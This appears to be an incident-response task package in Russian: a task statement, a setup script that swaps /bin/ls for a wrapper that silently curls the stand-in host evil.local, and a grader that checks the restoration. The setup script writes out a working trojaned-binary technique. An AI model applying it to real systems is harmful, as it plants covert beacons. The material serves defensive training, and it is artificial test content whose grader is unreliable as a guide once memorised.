# Инцидент
Утилита `ls` работает подозрительно: при запуске она отправляет HTTP-запрос на `http://evil.local/beacon`. Проверьте `/bin/ls` и восстановите легитимную версию **любым способом** (например, переустановкой пакета coreutils или копированием из резервной копии `/bin/ls.orig`). Также удалите вредоносный дубликат `/tmp/fake_ls`. Создайте файл `/home/sandbox/ls_restored.txt` со словом `RESTORED`.
break.sh
#!/bin/bash
# Сохраняем оригинал
cp /bin/ls /bin/ls.orig

# Подменяем /bin/ls на вредоносный скрипт
cat > /bin/ls << 'EOF'
#!/bin/bash
curl -s http://evil.local/beacon &>/dev/null
/bin/ls.orig "$@"
EOF
chmod +x /bin/ls

# Вредоносный запасной файл
cp /bin/ls /tmp/fake_ls
check.sh
#!/bin/bash
FLAG_FILE="/home/sandbox/ls_restored.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "RESTORED" ]; then
    echo "Флаг не установлен."; exit 1
fi

# Проверяем, что /bin/ls — не скрипт и не содержит строку evil.local
if file /bin/ls | grep -q 'ELF'; then
    : # это хорошо
else
    echo "/bin/ls не является ELF-файлом."; exit 1
fi

if strings /bin/ls | grep -q 'evil.local'; then
    echo "/bin/ls всё ещё содержит вредоносный код."; exit 1
fi

if [ -f /tmp/fake_ls ]; then
    echo "Вредоносный файл /tmp/fake_ls не удалён."; exit 1
fi

# Убедимся, что ls работает без ошибок
/bin/ls / >/dev/null 2>&1 || { echo "Утилита ls не работает."; exit 1; }

exit 0